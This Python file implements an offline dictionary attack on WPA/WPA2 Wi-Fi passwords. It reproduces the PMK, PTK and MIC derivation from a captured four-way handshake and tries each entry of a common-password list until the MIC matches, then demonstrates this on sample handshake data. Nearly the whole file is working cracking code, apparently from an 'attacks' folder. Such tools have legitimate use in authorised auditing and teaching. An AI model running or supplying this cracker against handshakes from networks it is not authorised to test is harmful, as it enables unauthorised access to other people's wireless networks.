
import hashlib
import hmac
path = "networks\\attacks\\Aircrack-ng\\1000-most-common-passwords.txt"


class WiFiVerifier:
    def _custom_prf512(self, key: bytes, label: bytes, data: bytes) -> bytes:
        """
        Key expansion function (PRF-512) to generate the PTK from the PMK.
        """
        blen = 64
        i = 0
        R = b""
        while len(R) < blen:
            hmac_sha1 = hmac.new(key, label + b"\x00" + data + bytes([i]), hashlib.sha1)
            R += hmac_sha1.digest()
            i += 1
        return R[:blen]

    def check_pass(self, password: str, cyper_msg: dict, arg=None) -> bool:
        """
        Verifies a password against handshake data by automatically detecting the protocol version
        (WPA or WPA2) from the EAPOL frame itself.
        """
        # 1. Convert handshake data to byte arrays
        ssid = cyper_msg["ssid"].encode("utf-8")
        ap_mac = bytes.fromhex(cyper_msg["ap_mac"].replace(":", ""))
        client_mac = bytes.fromhex(cyper_msg["client_mac"].replace(":", ""))
        anonce = bytes.fromhex(cyper_msg["anonce"])
        snonce = bytes.fromhex(cyper_msg["snonce"])
        target_mic = bytes.fromhex(cyper_msg["mic"])
        eapol_frame = bytes.fromhex(cyper_msg["eapol_frame"])

        # 2. Auto-detect protocol version from the Key Information field (bytes 5-7)
        key_info = int.from_bytes(eapol_frame[5:7], byteorder="big")
        key_version = key_info & 0x0007  # Extract the lower 3 bits (Key Descriptor Version)

        # 3. Calculate the PMK (identical in WPA and WPA2)
        pmk = hashlib.pbkdf2_hmac(
            hash_name="sha1",
            password=password.encode("utf-8"),
            salt=ssid,
            iterations=4096,
            dklen=32
        )

        # 4. Sort MAC addresses and nonces, and derive the PTK
        mac_pair = min(ap_mac, client_mac) + max(ap_mac, client_mac)
        nonce_pair = min(anonce, snonce) + max(anonce, snonce)
        data = mac_pair + nonce_pair

        ptk = self._custom_prf512(pmk, b"Pairwise key expansion", data)
        kck = ptk[:16]  # The first 16 bytes are the Key Confirmation Key (KCK)

        # 5. Select the signature algorithm based on the version auto-detected from the packet
        if key_version == 1:
            # Version 1 = WPA (TKIP) -> HMAC-MD5 signature
            calculated_mic = hmac.new(kck, eapol_frame, hashlib.md5).digest()
        elif key_version == 2:
            # Version 2 = WPA2 (CCMP/AES) -> HMAC-SHA1 signature (truncated to 16 bytes)
            calculated_mic = hmac.new(kck, eapol_frame, hashlib.sha1).digest()[:16]
        else:
            raise ValueError(f"Unsupported Key Descriptor Version: {key_version}")

        # 6. Secure constant-time comparison
        return hmac.compare_digest(calculated_mic, target_mic)

def get_list(path=path):
    with open(path,"r") as file:
        return file.read().split("\n")
    return []

def gen_pass(cyper_msg,list_path = path,check_pass_func = None,arg = None):
    if check_pass_func is None:
        verifier = WiFiVerifier()
        check_pass_func = verifier.check_pass
    
    top_pass_list = get_list(list_path)
    for password in top_pass_list:
        password = password.strip()
        if check_pass_func(password,cyper_msg,arg):
            return password

    return None

if __name__ == "__main__":
    verifier = WiFiVerifier()

    # Mathematically valid test data for password "password123" and network "TestNet"
    cyper_msg = {
        "ssid": "TestNet",
        "ap_mac": "00:11:22:33:44:55",
        "client_mac": "66:77:88:99:aa:bb",
        "anonce": "0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20",
        "snonce": "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201",
        "mic": "4f4bf09b7791abfdbffd64056464f953",
        "eapol_frame": (
            "0103005f02010a00000000000000000001"
            "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201"
            "0000000000000000000000000000000000000000000000000000000000000000"
            "000000000000000000000000000000000000"
        )
    }


    # Direct check of a single password (should print True)
    print("Direct check ('password123'):", verifier.check_pass("password123", cyper_msg))
    print("Direct check ('wrongpass'):  ", verifier.check_pass("wrongpass", cyper_msg))

    # Run the scan on the password list from your file
    found = gen_pass(cyper_msg, path, verifier.check_pass)
    print("Found password from list:", found)